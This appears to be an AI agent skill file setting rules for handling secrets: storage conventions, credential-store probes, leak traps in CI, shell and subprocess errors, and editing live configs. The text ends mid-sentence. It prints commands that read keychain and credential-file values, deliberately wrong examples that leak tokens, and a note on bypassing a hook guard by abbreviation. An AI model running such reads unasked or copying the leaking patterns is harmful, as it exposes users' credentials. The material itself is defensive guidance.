---
name: secrets-hygiene
description: "Use when handling any secret: API key, password, token, PAT, OAuth/OIDC client secret, device credential, account ID. Gitignored config files, secret stores, expiry and rotation, leaked literal response, GitHub Actions secrets, Entra OIDC and RBAC, identifying a found token or comparing secrets without reading them, secrets in argv, tracebacks, scratchpad files, heredocs or sudo -S stdin, editing a live token config. Never print or persist a secret. Not for Vault (use `hashicorp-vault-ops`) or certificate issuance (`cert-manager`, `lets-encrypt`)."
license: MIT
metadata:
  version: 1.17.0
---

# Secrets Hygiene

> **Skill marker**: When applying this skill, begin your reply with `[skill: secrets-hygiene]` on its own line so the transcript shows the skill fired. If multiple skills fire on the same reply, emit each marker on its own line at the top: transparency over neatness.

## Overview

Secrets (passwords, API keys, tokens, device credentials, identities) live ONLY in gitignored secret files. Real literals never leak into tracked artefacts, prose docs, commit history, CI logs, or tool output that gets persisted. Per-deployment identities come from the configured secret store, not from defaults baked into the code.

**Core principle:** the only place a real secret may appear is the gitignored secret file on the machine that needs it.

## The Iron Rule

```
NO REAL CREDENTIAL VALUES IN TRACKED ARTEFACTS, EVER.
NO USER IDENTITIES OR ACCOUNT IDS BAKED INTO SHIPPED CODE.
TREAT REAL CREDENTIALS AS NON-ROTATABLE UNTIL THE USER CONFIRMS OTHERWISE.
```

## Where secrets live

Secrets live in gitignored files only. **Check first whether the estate or project pins a secret-file convention**, in its standing rules, memory, or `CLAUDE.md` / `AGENTS.md`. Where one exists it decides this, and it overrides both the default below and whatever the surrounding language usually does. Credentials are exactly the surface an estate pins, so do not infer the convention from the file extensions you happen to see.

### Default for a new project: one `config.toml`

Absent such a rule, default to a single **`config.toml`** (gitignored, operator-populated, holds the real values) paired with a tracked **`config.example.toml`** template. One convention per project, not a mix of `.env` and `config.ini` and `config.py`. Three reasons it beats the per-language habits:

- **Non-executable.** A stray line in `config.toml` is a parse error. A stray line in `config.py` runs.
- **Handles structure.** Arrays-of-tables express a device list or a per-environment block directly; `.env` flattens everything to strings and invites `FOO_1_HOST` naming.
- **One place to look.** A project with three secret formats has three gitignore entries, three loaders, and three chances to track one by accident.

Python reads it with stdlib `tomllib` on 3.11+ (`tomli` below that), so this costs no dependency on a modern runtime.

### Two layers, and what each one holds

A project that uses a command-line tool such as `gh` plus its own runtime configuration has two secret surfaces, and they are not interchangeable.

- **Developer tooling.** A tracked `.envrc.example` and a gitignored `.envrc` export only the variable a tool reads (for GitHub, `GH_TOKEN`), taken from the credential store, because that tool reads an environment variable and cannot read TOML. Export a second name only where a named tool reads it, and say which in the file. An agent's shell call does not inherit the user's direnv, so the read goes first in the call (see Probing the credential store).
- **Runtime secrets.** The program's own credentials live in `config.toml`, read by its own loader.

**Precedence, when both exist.** Absent an estate rule, the config file wins. An environment variable of a documented name is an override only where the project says so; when it disagrees with the file, log that fact by the variable's name and never its value or length, and carry on with the file. A silent override is how a stray exported variable changes a tool's behaviour with nothing to show for it.

**One name, one identity.** When a variable name could mean more than one account (a token for a person and a token for an automation account), the project's operating file says which one it is, in one place. A template that exports the other identity while the code expects this one is a defect, and it fails quietly: the call works and writes as the wrong person.

**Declared exceptions.** A runtime that cannot use `config.toml` (a framework that reads only `.env`, a platform that injects values from a secrets service) says so in its own operating file with the reason, so an exception is a recorded choice and not an oversight.

### What you will meet in existing projects

These are the established per-language names. Recognise them, and **match the surrounding project** rather than half-migrating it:

- `config.py` (Python services)
- `.env` / `.env.local` (Node, Vite, generic shell)
- `secrets.json` / `secrets.yaml`
- `*.local.toml` (Rust, Cargo workspaces)

Migrating an existing `config.py`-secret project is a bounded piece of work, not a side effect of unrelated changes: add `config.toml`, replace `config.py` with a tracked secret-free adapter that loads it and re-exposes the same imported names (so call sites do not churn), then move the old secret-bearing file aside. Propose it as its own change; never leave a project half-converted.

Pair every gitignored secret file with a tracked sample template using that project's naming convention (`config.example.toml`, `config.py.sample`, `.env.example`). The sample illustrates schema and comments; values are placeholder literals like `'CHANGE_ME'`, `'<your-api-key>'`, or empty strings.

## Where secrets MUST NEVER appear

- README, plans, AGENTS.md, design docs, runbooks, ADRs, any human-written prose.
- Commit messages, branch names, PR titles, PR descriptions, code review comments, CI logs.
- Any tracked `*.sample` / `*.example` / `*.template` (use placeholder literals, never real values).
- TodoWrite entries, plan files, persisted summaries, agent return messages.
- Bug-report scaffolds, support tickets, screenshots without redaction.
- A scratchpad, temp file, or any working file outside the repo. No gitignore entry covers it, no pre-commit hook sees it, and nothing ever cleans it up (see Never materialise a secret as a file below).

When discussing the gap in writing, say "the hardcoded `wrsroot` password" or "the device root credential", never the value itself.

**CI log masking is not a control.** GitHub Actions masks the literal secret value in logs, and that is all it does. Two ways a secret walks straight past it:

- **Derived values are not masked.** `ENCODED=$(echo "${{ secrets.API_KEY }}" | base64); echo "$ENCODED"` prints cleanly. Any transform (base64, hash, substring, JSON-wrap) defeats the mask.
- **Secrets written to files leave in artifacts.** `echo "${{ secrets.DEPLOY_KEY }}" > deploy_key.pem` followed later by an `upload-artifact` with `path: .` ships the key. Artifacts are neither signed nor scanned.

Treat masking as a courtesy, never as the reason a pattern is safe. Same family as the `set -x` and `curl -v` leaks above.

## Probing the credential store

Two distinct operations on a credential store: **probe** (does this credential exist?) and **use** (give me the value so I can pass it to a consumer). They need different patterns; mixing them up leaks the value into shell stdout, which lands in CI logs, agent transcripts, and terminal scrollback.

### Probe: exit code only, never the value

Use the credential store's lookup-by-metadata mode and redirect output:

| Store | Probe |
|---|---|
| macOS Keychain | `security find-generic-password -s NAME > /dev/null 2>&1 && echo found` |
| Windows Credential Manager | `cmdkey //list \| grep -qi NAME && echo found` in Git Bash (`cmdkey /list` in PowerShell or cmd). `cmdkey /list` prints target names, type and user only, never a value. **In Git Bash write the flag with two slashes**: a single `/list` is rewritten into a file path and the tool answers "The command line parameters are incorrect", which a script that discards stderr reads as "not found" |
| Linux libsecret | `secret-tool lookup KEY VALUE > /dev/null 2>&1` |
| GNU pass | `pass show NAME > /dev/null 2>&1` |
| 1Password CLI | `op item get NAME > /dev/null 2>&1` |
| HashiCorp Vault | `vault kv get -field=value PATH > /dev/null 2>&1` |
| Env var | `[[ -n "${MY_VAR:-}" ]] && echo set` |

NEVER probe with `-w`, `--show-password`, `--raw`, `-field`, or any other flag that prints the value, unless the output is redirected to `/dev/null` or piped straight into a consumer in the same command.

### Use: inline pipe to the consumer, never via an echoed variable

When you need the value, fetch and consume it in the same command so the value never lands in a free variable that might be printed later:

```bash
# Right: assignment consumed in the same command, no free echo
GH_TOKEN=$(security find-generic-password -s gh_<org>_pat -w) gh pr list

# Right: stdin pipe, value never enters shell context
pass show docker | docker login -u USER --password-stdin

# Wrong: capture then echo (lands in transcript)
TOKEN=$(security find-generic-password -s gh_<org>_pat -w)
echo "Token starts with $TOKEN"

# Wrong: probe with -w and no redirect (lands in transcript)
security find-generic-password -s gh_<org>_pat -w && echo found
```

**These reads are for the main session.** A delegated sub-agent whose own definition forbids extracting a token does not run any of them: it reports the authenticated step as not checked, scoped to the surface it could not reach, and the main session runs that step. A brief that tells such an agent to fetch a credential contradicts its definition, and the definition wins.

**The same patterns on Windows.** Windows Credential Manager has no built-in command that prints a stored secret, so the value is read through a small helper (a script that calls the Win32 `CredRead` API). Build it so that it **refuses to print to a terminal** (check that stdout is redirected) and so that its "test" action prints identity and expiry only. Then the right form is the same as above, with the helper in place of `security`:

```bash
# Right: consumed in the same command, never an echoed variable
GH_TOKEN="$(pwsh -NoProfile -File <helper> -Action Get -Name gh_<org>_pat)" gh pr list

# Wrong: the helper's output sent to a file, so the secret persists
pwsh -NoProfile -File <helper> -Action Get -Name gh_<org>_pat > tok.txt

# Wrong: a pipe to head, tee or less. The helper sees a pipe and prints the value
pwsh -NoProfile -File <helper> -Action Get -Name gh_<org>_pat | head -c 120
```

**A terminal-refusal guard is weaker than it sounds: a pipe counts as "redirected".** The check is "stdout is not a terminal", so `| head`, `| tee`, `| wc` and `> file` all pass it and the helper prints the full value. Do not test the refusal against a live entry, because the test is the leak (a real session printed a live PAT into its transcript this way, 2026-12-23). To prove the refusal, run it with no pipe, so stdout is the terminal; to prove the helper works, use its `SelfTest` or `Test` action, which never prints a value. The only safe consumers of `Get` are a command substitution that becomes an environment variable, and an inline pipe to the real consumer.

PowerShell accepts any unambiguous prefix of a parameter name (`-A Get`, `-Action:Get`), so a rule or a hook that guards the fetch must match those forms too, or it is bypassed by the abbreviation.

**Same entry name on every host, but check what the lookup returned.** The service name alone is enough on macOS. Adding `-a "$USER"` only matches an entry created with that account, and a mismatch returns an empty value that fails later as a 401 or a silent anonymous call, far from the cause. Test the result for non-empty before using it.

**An API that returns success without a key proves nothing.** Some services answer 200 to an anonymous request, so "it returned 200" does not show the stored key was used. Prove a key by effect: the stored key must get 200 and a deliberately wrong but well-formed key must get the rejection status (404 for the NVD API). A credential helper's test action is the right place for that check.

Beware `set -x` / `set -v` debug modes; they echo variable assignments to stderr, leaking the right-hand side. Disable them around credential-fetching commands. Beware `-v` / `--debug` on consumer tools: curl logs `Authorization:` headers; some CLIs log token values on token-set events.

## Characterising a credential without reading it

Probe and use are not the only two operations. A third comes up constantly and has no obvious recipe, so people reach for the value by default: questions **about** a credential rather than about its existence. Are these two the same secret? Which one is this, if you have found it stray? What can this one actually do? When does it expire?

Each has an answer that touches no value at all. Reading the value to find out is precisely what the question was trying to avoid, so treat "I will just look at it" as the failure mode, not the fallback.

### Are these two the same secret?

Hash each one **in place, on the host that holds it**, and compare only the digests. Nothing secret crosses the network, nothing lands in a transcript, and the answer is exact rather than inferential.

```bash
# Run separately on each host. Print a short prefix, never the full digest.
security find-generic-password -s <entry> -w | tr -d '\n' | shasum -a 256 | cut -c1-12   # macOS Keychain
pwsh -NoProfile -File <helper> -Action Get -Name <entry> | tr -d '\n' | sha256sum | cut -c1-12   # Windows, Git Bash
sudo cat /path/to/secret | tr -d '\n' | sha256sum | cut -c1-12                            # a file on a Linux host (sha256sum; shasum -a 256 on macOS)
```

- **Normalise before hashing, on both sides.** A trailing newline changes the digest, so two hosts whose extraction commands differ in that one respect report "different secrets" for an identical value. `tr -d '\n'` on every side, or the comparison is worthless in the direction that matters (a false "these differ" reads as reassuring).
- **Hash the whole value, not a substring of it.** Extracting the candidate with a regex and hashing the capture, while hashing the full value on the other side, compares two different strings and reports a false "different". A capture that trims even one character guarantees the mismatch. See *Which credential is this?* below for the case where that same slip produced a confident, wrong "matches no live credential".
- **Print a prefix, not the whole hash.** Twelve hex characters distinguish a handful of candidates and are useless for anything else.
- **It is still a read**, done by a process rather than by you, so do it only with the owner's say-so.

### Which credential is this?

You have found a stray credential, a token in a scratchpad file, an unlabelled store entry, a value in a log, and you need to know WHICH one it is before you can judge the exposure or rotate the right thing. The reliable answer is to **ask the issuer**: make one live, read-only whoami call against the service the credential authenticates to, and read the identity straight off the response.

| Service | Whoami call |
|---|---|
| Asana PAT | `GET /users/me` returns the account name and email |
| GitHub token | `GET /user` (the `x-oauth-scopes` header carries its scopes) |
| AWS key | `aws sts get-caller-identity` |
| Generic OAuth / OIDC | the provider's userinfo endpoint |

This is ground truth, and it leaks nothing the issuer does not already hold: you are handing the token back to the one party that minted it. It beats reasoning from local digests, which is only ever as good as the expression you wrote to extract the candidate.

**Do not identify a found credential by a self-authored local comparison unless you have first proved the comparison works.** The trap is subtle and it fails silent.

**Dated origin, 2026-08-23.** A scratchpad sweep tried to match a found token against the live credentials by hashing each. On one side it hashed the **regex match**; on the other, the **whole stripped value**. The regex captured a truncated span, so the two sides hashed two different strings, the digests differed by construction, no error was raised, and the sweep reported the file as **matching no live credential**, a clean and authoritative-looking result. The file was in fact the current live token. It is the anchored-survey shape turned inward: a pattern you chose yourself makes a non-match evidence about the pattern, not about the data, so a clean negative confirms your expression rather than the credential.

**The two guards, for when you must compare locally rather than ask the issuer:**

- **Hash the WHOLE candidate string on BOTH sides.** Never a regex-extracted span on one side and the full value on the other; that is exactly the slip above.
- **Seed a known-positive control.** Include a value you KNOW is present and confirm the comparison flags it, before you trust any negative. A comparison that cannot find a credential it should find is telling you about itself, not about the data.

**Elimination from a list is not proof, even a careful one with a documented difference backing it.** A found credential narrowed down to two or three live candidates by digest comparison, expiry, and account identity is still narrowed by inference, not confirmed. A capability check (does this one have write access, does it read as one thing or another) is tempting to use as the final discriminator, and it can be actively wrong when more than one candidate shares the capability being tested, or when a permission field describes the resource owner rather than the specific credential (see *What can this credential actually do?* below for the same trap in a different shape).

**Dated origin, 2026-09.** A found credential was narrowed to two live candidates by digest comparison against every known store. A capability probe pointed at one of them; deleting that one and re-testing the found value showed it was STILL live, meaning the probe's signal had been backwards for this pair. Only deleting the other candidate and re-testing killed it. Deleting the wrong candidate first was not free either: it happened to be a live credential something else genuinely depended on, so a wrong guess here has a real cost, not just a wasted step.

**Delete-and-retest is the only fully definitive confirmation once you are down to inference between live candidates.** It costs nothing extra when the candidate needs rotating regardless of which one turns out to be the match, which is the common case once you are already at "found a credential, do not know its origin, need to revoke it". Order candidates by your best evidence rather than arbitrarily, because a miss on the wrong one has its own blast radius: confirm what depends on a candidate before deleting it as a test, not only after.

**When the credential is scoped to an organisation, check the organisation's own credential-management page, not only the individual account's.** Most platforms with org-scoped fine-grained tokens (GitHub's fine-grained personal access tokens are one instance) expose an org-level view listing every token with access to that org's resources, from every identity that holds one, not just your own. An individual's own token list is a strict subset and can miss tokens issued by service accounts or other admins entirely; the org-level list is the more complete and authoritative one to search when the resource in question is org-owned.

### What can this credential actually do?

Two traps first, because both produce a confident wrong answer.

**A self-reported permission field usually describes the principal, not the credential.** GitHub's `GET /repos/{owner}/{repo}` returns a `permissions` object, and for a fine-grained PAT it reflects **the user's role on the repo**, not the token's scope. A read-only token and a write token held by the same admin return an identical all-true `{admin, maintain, push, triage, pull}`. Check what any such field is actually a property of before letting it answer a question about a credential.

**A credential's name is a note somebody typed.** "Read-only" in a token's label, an entry name, or a prior memory note is not evidence, and neither is identifying a credential by elimination from a list.

The recipe is an **inert write probe**: a call the permission gates, chosen so it mutates nothing even when it succeeds.

| | |
|---|---|
| Probe | `PATCH /repos/{owner}/{repo}` with an **empty JSON body** |
| Denied | `403 Resource not accessible by personal access token` |
| Permitted | `200`, and no field changes, because the body names none |

- **Always run a control.** This is the load-bearing half, not a nicety. A bare 403 could equally mean a wrong URL, a resource the credential cannot see, or a dead credential; only a paired success from a known-good credential proves the probe detects the capability when it is there.
- **Verify nothing moved afterwards** from a timestamp the service maintains (`updated_at`, a version counter, an audit entry), so "inert" is observed rather than assumed.
- **The shape generalises.** Look for a call the permission gates but whose payload can be empty or a no-op write of the current value. Where no such call exists, say the capability is untested rather than inferring it; a genuinely mutating test only causes damage in exactly the case you were testing for.

### When does it expire?

Ask the service, not the credential's type and not a note beside it. Many APIs return expiry on any authenticated call, for example GitHub:

```bash
curl -sI -H "Authorization: Bearer $TOK" https://api.github.com/user \
  | grep -i github-authentication-token-expiration
```

**An absent field means no expiry is configured, not that this kind of credential does not report one.** The inference from type is the easy mistake and it is backwards: two tokens of the same kind, issued from the same account, will differ here purely because of what was chosen at creation.

**A non-expiring credential flips the risk rather than removing it.** It will never cause the outage that a lapsed one causes, so nothing ever forces a rotation and nothing prompts anyone to think about it. The exposure moves from availability to security: standing access, held indefinitely, usually shared more widely than anyone remembers. Record it as an accepted risk with a named owner, or rotate it; what it must not be is unlisted because it never breaks.

Whether that matters depends entirely on the capability, which is why the write probe above comes first. A non-expiring **read-only** credential on an unattended host is a reasonable posture; the same credential with write scope is the thing to raise.

## Treat as non-rotatable by default

Many real-world credentials cannot be rotated cheaply, sometimes not at all from your side: vendor-set device passwords, infrastructure root accounts, supplied API keys, hard-coded firmware credentials, OEM SNMP communities. Don't assume rotation is available. The defence is *not leaking in the first place*.

If a leak happens, rotation is the user's call (it may not be possible). Scrub the file regardless; git history is permanent.

## One source of truth, scoped sensibly

Don't fragment the same credential across many places. Each project gets a single canonical secret file pattern. If scoping is needed (one config per service / device class), keep it consistent within the project and document the scope.

| Good | Bad |
|---|---|
| One `config.py` per service folder, documented | The same `aaa_password` literal copy-pasted across five scripts |
| One `.env` for the app + `.env.test` for the suite | Three different files with overlapping values |
| One per device class (`mikrotik.env`, `ubiquiti.env`) | One per device, multiplying with the fleet |

When in doubt, prefer fewer, broader configs over many narrow ones.

## Per-deployment identity from the secret store

Never embed user identities, PATs, contact handles, account IDs, or "the developer's email" in shipped code. Adapters require these as constructor parameters; the wiring layer reads them from the project's secret store (`packages/secrets`, env vars, secret manager, whatever the project uses). No defaults that point to a developer.

Wrong:
```ts
const ESCALATE_TO = "alice@example.com";  // baked into source
```

Right:
```ts
class Notifier {
  constructor(private opts: { escalateTo: string }) {}
}
// wiring layer:
new Notifier({ escalateTo: secrets.read("ESCALATE_TO") });
```

## Static credentials track expiry

Every PAT, API key, signed cert, OAuth refresh token, or otherwise long-lived static credential carries an `expiresAt` field somewhere a monitor can read it. Seven days before expiry, raise an urgent rotate-in-place ticket. Rotation uses the secret store, never a redeploy.

Read the expiry off the service where it offers one (see Characterising a credential without reading it above), rather than off the credential's type or a note beside it. If the upstream system genuinely does not expose an expiry, store the issue date plus the documented validity window (e.g. "GitHub fine-grained PATs: 1 year max") and compute `expiresAt`.

## How to apply (workflow)

1. Add the real config file's name to `.gitignore` BEFORE the first `git add`. Patterns to include up-front: `*.env`, `**/config.py`, `**/secrets.json`, `**/*.local.toml`.
2. Create the tracked sample template alongside it, with placeholder values.
3. Never quote a real literal in tool output that gets persisted (TodoWrite, plan files, summaries, commit messages).
4. When extracting a real value from one place to another, use ssh + grep + redirect on the remote machine so the literal never lands in your local tool output. Then `scp` or `rsync` the file back if needed.
5. When wiring per-deployment identity, read from the secret store; do not default to a developer's handle.
6. Never point a subagent at a live secret file. Do credential-adjacent extraction yourself in the main agent, projecting only the non-secret fields (see below).
7. Never write a secret to a file for convenience. Source it into an environment variable in the same shell invocation that uses it, and where a value must genuinely persist, persist a mode-0700 wrapper that sources it rather than the value itself (see below).

   **A refused call creates nothing, so the answer is the split, not the file.** A PreToolUse guard on Write, Edit and Bash refuses two shapes that would put a live credential on disk: a full-entropy credential value in content being written, and one Bash command that fetches a secret from the platform store and redirects or tees its output to a file. The guard applies to sub-agent tool calls too. The compliant shape is three calls: write a script that reads the secret inside its own process, `ls` the script, then run it. Do not answer a refusal by writing the value somewhere else in a separate step.

8. Wrap every credential-bearing shell-out so the FAILING path is scrubbed too. A raised exception stringifies the whole argument list, and the output scrubber never runs on that path (see below).

## Never delegate a live secret-file read to a subagent

A subagent (Explore, general-purpose, a Workflow `agent()`) cannot be relied on to honour a "do not quote the secret" brief. Even an explicit instruction like "note the file's structure only, never quote a credential literal" gets disobeyed: the subagent reads the gitignored `config.py` / `.env` and quotes the live token verbatim in its return message, which lands in the transcript (a persisted artefact).

The brief is not the control. The control is **never giving the subagent access to the live secret in the first place**:

- Point the subagent at the tracked `*.sample` / `*.example` template (placeholders only) to learn the schema, never at the live secret file.
- Do the extraction of real device lists / inventory yourself in the main agent, server-side, projecting only the non-secret columns. Guard the projection so a secret field can never print even if the schema is wrong:

  ```python
  # name@0, ip@1; credential is @2+. Print only 0 and 1, and only if @1 looks like an IP.
  import re; ipre = re.compile(r"^\d{1,3}(\.\d{1,3}){3}$")
  for el in elements:
      ip = el[1] if ipre.match(str(el[1])) else "<non-ip-suppressed>"
      print(el[0], ip)   # the @2+ token/password is never referenced
  ```

If a subagent does leak a literal, follow Leak response below; the transcript `.jsonl` is a persisted artefact, so treat the credential as exposed even though no tracked file changed.

## Scrub subprocess exceptions, not just captured output

Scrubbing a subprocess's captured stdout and stderr does not cover the leak path, because **on the raising path there is no captured output for the scrubber to run on**. The exception itself carries the argument list.

`subprocess.run(..., timeout=T)` raises `TimeoutExpired` on expiry, and its `str()` is `Command '[...full argv...]' timed out after Ts`. `check=True` raises `CalledProcessError` with the same shape. Left un-caught, that propagates to stderr and into whatever persists it. So a call like `ssh -i <key> user@host ...` prints verbatim, host, user and key path included, from a code path that looks scrubbed because the success path is.

**The rules:**

- **Wrap every credential-bearing `subprocess.run` in try/except for `TimeoutExpired` AND generic `Exception`.** In the handler print a fixed, scrubbed message (`"REMOTE TIMEOUT after Ns"`), never `str(e)` raw. If you must surface detail, put it through the same substitution the success path uses.
- **Keep the credential out of the argument list in the first place**, which is the fix that survives a handler you forgot. Pass it by environment variable or on stdin. This is the same reason not to embed a token in a clone URL: a failing subprocess stringifies its argv, and the environment is not in the exception.
- **Set `stdin=subprocess.DEVNULL` on remote sub-commands**, so a stray prompt cannot hang and trip the timeout that raises in the first place.
- **Prefer a short remote timeout plus a keepalive** (`ServerAliveInterval` for ssh), so a dead link fails fast rather than parking on the outer timeout.
- The same shape appears wherever a wrapper stringifies its command: shell `set -x`, a CI step echoing its own invocation, a retry library logging the failed call, a language runtime's default traceback. Ask what the FAILING path prints, not the succeeding one.

**Dated origin, 2026-07-11.** An `ssh ... python3 -` wrapper's `subprocess.run(timeout=120)` expired during a config migration. The raw `TimeoutExpired` printed a production host's public IP address into the transcript. No tracked file, commit, PR or log was touched, since all of those carried only field names and placeholders; the exposure was transcript-only, which is precisely why the output scrubber had looked sufficient.

## Brace every variable expansion followed by a literal colon, in zsh

A shell running **zsh** (not bash) reads `:` immediately after a **bare, unbraced** `$VAR` as a history-style **modifier** flag (`:t` tail/basename, `:h` head/dirname, `:r` root, `:e` extension, `:s`, `:g`, `:l`, `:u`, `:q`, `:a`, ...), even inside double quotes. `"$TOK:token"` is parsed as "$TOK, then apply the `:t` modifier", which silently consumes exactly the two characters `:t` and leaves the literal remainder (`oken`) appended directly to the unmodified value, with the separating colon gone entirely.

**Why this is a credentials issue, not just a correctness one.** `curl -u "$TOK:token"` under this bug hands curl a single argument with no colon in it at all. Curl's real, documented behaviour for `-u user` with no password is to fall back to an interactive password prompt (`Enter host password for user '<value>':`), and it prints that prompt, **with the value verbatim**, to whatever is capturing the command's output. If that output is a persisted transcript (an agent tool result, a CI log, a session recording), the live credential is now sitting in it, unredacted, under a message that looks like an unrelated SSH/network glitch rather than a credential leak. Nothing about the command errors in a way that flags itself as a secrets problem; it just looks like flaky connectivity.

**The fix is not a letter list, it's a habit.** Brace every expansion that is followed by a literal colon: `"${TOK}:token"`, `"${SHA}:path"`, `"${F}:h"`. This costs nothing when the following letter would have been harmless and closes the hole when it would not. Never rely on remembering which single letters are modifiers (`t`, `h`, `r`, `e`, `s`, `g`, `l`, `u`, `q`, `a`, ...); any of them can appear as the first letter of an ordinary literal suffix.

**Confirmed 2026-09-19** (an internal-only service token, reachable only from an internal host): reproduced deterministically with throwaway values (`echo "$P:t"` where `P=/usr/local/bin` printed `bin`, the zsh `:t` modifier working exactly as designed), isolating the mechanism to plain shell text substitution (it fired identically for a bare `echo`/`printf` with no curl or network involved at all), confirming it is unrelated to curl, to the network, or to the specific host. Both the original exposure and its recurrence were genuine, full, unredacted exposures of the live token value, not a network fluke or a redaction-decoy artefact; the credential was rotated once the mechanism was understood. The diagnostic method is worth keeping: test with a disposable/fake credential first, never the live one, so the diagnosis is not itself a new leak. The underlying shell mechanism, the zsh history-modifier family, was already a known gotcha (it had shown up generically via a `git show "$SHA:path"` misread) before this recurrence gave it a credential-exposure instance.

## A pipe plus a heredoc into `python3 -` feeds the interpreter the secret, in zsh

`some-secret-source | python3 - <<'PY' ... PY` looks like "pipe the secret in, read the script from the heredoc". In **zsh** (multios is on by default) both redirections apply and stdin becomes the pipe **followed by** the heredoc. Python reads the piped value as the first line of the **program**, fails to parse it, and the `SyntaxError` or `NameError` prints that line in full. A credential is now in the transcript, with no file, flag or subprocess involved.

**Reproduce it with a dummy**, never a real value: `echo FAKE-VALUE-123 | python3 - <<'PY'` followed by a one-line script raises `NameError: name 'FAKE' is not defined`, while the same dummy piped into `python3 script.py` is read correctly by `sys.stdin`.

**The rules:**

- Pass a secret to a script by **file argument**: the secret source piped into `python3 /path/script.py`, the script reading `sys.stdin.readline()`. The script file holds no secret.
- Never a pipe into `python3 -`, never a pipe plus a here-string, never any form where stdin is claimed twice. If code must be inline, put the secret in an environment variable inside one command substitution and read `os.environ`.
- Write the script to a file with the editor or file-write tool, not a heredoc, which also keeps fake-secret fixtures out of shell commands that a write guard may refuse.
- It is the same family as the colon-modifier trap above: a shell mechanic, not a flag you knew to avoid, so the rule has to be a habit rather than a check on credential-store commands. Follow Leak response if it happens.

## Never materialise a secret as a file

A secret written to a file for convenience and then left there is the leak that none of the controls above catches. It never reaches the transcript, so no scrubber and no redaction brief applies. It sits outside the repo, so no gitignore entry and no pre-commit hook fires. And nothing ever sweeps a scratchpad, so the file simply outlives the command that needed it, indefinitely and unwatched.

**Recognise the shape, because it comes from a real difficulty rather than from carelessness.** A token has to reach several commands across several tool calls without ever being echoed. Writing it to a file feels like the careful option next to pasting it onto a command line, and for the transcript it genuinely is. It is worse for the disk, and only the transcript half ever gets checked.

**The rules:**

- **Source the value into an environment variable inside the same shell invocation that uses it**, as the first statement of that call, exactly as the Use pattern under Probing the credential store prescribes. The value then lives in one process and dies with it.
- **Where a value must genuinely persist across invocations, persist a wrapper, not the secret.** A mode-0700 script that sources the credential at run time and never prints it. The artefact that survives is the wrapper; the secret stays in the store.
- **At any boundary gate, sweep the session scratchpad as well as the repo.** A secret-shaped file outside the working tree is invisible to every git-based check, which is exactly why nothing has ever reported one. Where you already hold the value, match by **digest** rather than by opening the candidate file (see Characterising a credential without reading it above), and report the finding by **filename, size, mode and length** only.
- **Remove with `rm -P`** so the bytes are overwritten rather than merely unlinked, and then follow Leak response below. Say plainly that **rotation is the operator's call**: finding one copy is not evidence it was the only one, so do not quietly decide the exposure was small enough to skip the question.
- **Do NOT delete another session's scratchpad file unilaterally.** It is not yours, and it may be the only remaining evidence of *which* credential leaked, which is frequently worth more than removing the copy. Report it to the owner with the same filename, size, mode and length detail, and let them decide.

**Dated origin, 2026-08-23.** A live API token, in plaintext, at mode 0644, in a session scratchpad directory, found roughly nine hours after the command that needed it. It had never been in any repo, commit or PR, and the parent directory was 0700, so the blast radius was local disk only. Nothing detected it: it surfaced because a delegated agent happened to list that directory and mention the filename in passing. A **second, unrelated** token file, a day older, was then found in a different session's scratchpad. That second one is what makes this a pattern worth a rule rather than one session's slip.

## Editing a live secret-bearing config file without reading it

Adding a key or a table to a deployed `config.toml` that also holds a token is a routine request, and it can be done without the assistant ever seeing a secret. The rule is that you handle the schema and never the value: do not read, `cat` or echo the file, and do the whole edit server-side in one scripted step.

1. **Guard against a double apply.** Read the bytes in-process and abort if the section or key is already there, so a re-run cannot append twice.
2. **Back up with the mode and owner preserved.** Copy to `config.toml.pre-<change>-<YYYYMMDD>.bak`, then restore the original mode (typically 600) and owner. **Do not assume the backup is covered by `.gitignore`.** Ask git with the ambient input pinned out, because `git check-ignore` silently consults the user's global ignore file and so answers for the host rather than the repo: `git -c core.excludesFile=/dev/null check-ignore -v -- <file>`, paired with a control on a file you know is not ignored so that a clean pass is a fact about the repo. Prefer the `*.pre-<tag>.bak` shape, which the usual ignore patterns already match, over a `.bak-<tag>` variant they miss.
3. **Write to a temporary file, restore mode and owner, then replace atomically** with `os.replace`. Appending an array of tables at the end of the file is safe in TOML, but if your block holds both plain keys and a sub-table array, the plain keys must come first or they bind to the last sub-table.
4. **A bare key belongs to the table header that precedes it, so "append" is usually the wrong verb.** Insert it at the end of that section's own bare-key block, which is the line before the first table header of ANY kind that follows the section header, not before the first header that shares the section's name. Anchoring on the section name alone files the key under a neighbouring table, where it parses perfectly and is silently ignored.
5. **Re-parse and print structure only.** Load with `tomllib`, then assert the new key is reachable in the named section, that the section's key count rose, and that every other section is unchanged. Print table names and entry counts, never values. **Check first what the keys are**: in some configs the keys themselves are the sensitive data (tables keyed by person, by hostname or by account), and a keys-only dump of those leaks a directory while leaking no credential. For such a file print counts only.
6. **Verify through the application's own loader**, not just the parser. Load the config the way the tool does, assert the new value is populated, and confirm the consuming code path actually uses it. A file that parses is not a file that is wired up.
7. **Shred the backup the moment step 6 passes**, with `shred -u` (or `rm -P` where `shred` is absent). The backup exists to make one edit reversible and its job ends when the edit is confirmed working, usually inside the same turn. Kept, it becomes a standing copy of every secret in the file, one `git add -A` away from a commit, and nothing sweeps it. Every earlier step can be correct and the recipe still wrong in aggregate if this one is skipped; only a directory listing of the host shows it.

If the assertions in step 5 fail, restore from the backup before anything else, which is why step 2 keeps the mode and owner. Composes with Never delegate a live secret-file read to a subagent above (the caller writes that brief, so check it before sending).

## A password on stdin is safe only if the command consumes it

Putting a password on stdin keeps it out of argv, and that is the right instinct. It stops being safe the moment the
command does **not** read it. The failure shape: a script writes the password to `sudo -S -p ''` unconditionally.
Where sudo is **passwordless**, sudo never reads stdin, so the secret **stays on the stdin of whatever the command
spawns**: a container exec (`pct exec`, `docker exec`), a nested `ssh`, a subshell. That child can consume it as input,
echo it, or log it, in a place the script never looked at. Found in practice in an inventory tool and in one-off
scripts on 2026-11-27, and fixed in code.

- **Probe the no-password case first.** Run `sudo -n true` once. If it succeeds, run every command as
  `sudo -n <cmd> < /dev/null` and **never write the password at all**.
- **Where a password is needed, close stdin on anything that enters a child context.** Node-side commands take the
  password on stdin; a command that enters a guest is wrapped so the guest gets none:
  `sudo -S -p '' /bin/sh -c '<the fixed command> < /dev/null'`.
- **Never let a child's stderr decide a control path.** A guest that prints "password is required" must not abort the
  scan of its host. Judge sudo's own refusal only on the command sudo ran directly (exit status and a prefix match),
  never on text produced further down.
- **A credential timestamp does not carry across separate non-interactive ssh channels.** `sudo -v` in one exec channel
  does not authorise the next; on hosts that need a password each channel must supply it. Do not build on a cached
  timestamp (found live: four password-sudo hosts read as "not read" until the wrapper replaced it).
- **Put the logic in one shared module** and test both modes (passwordless and password), including a fake guest that
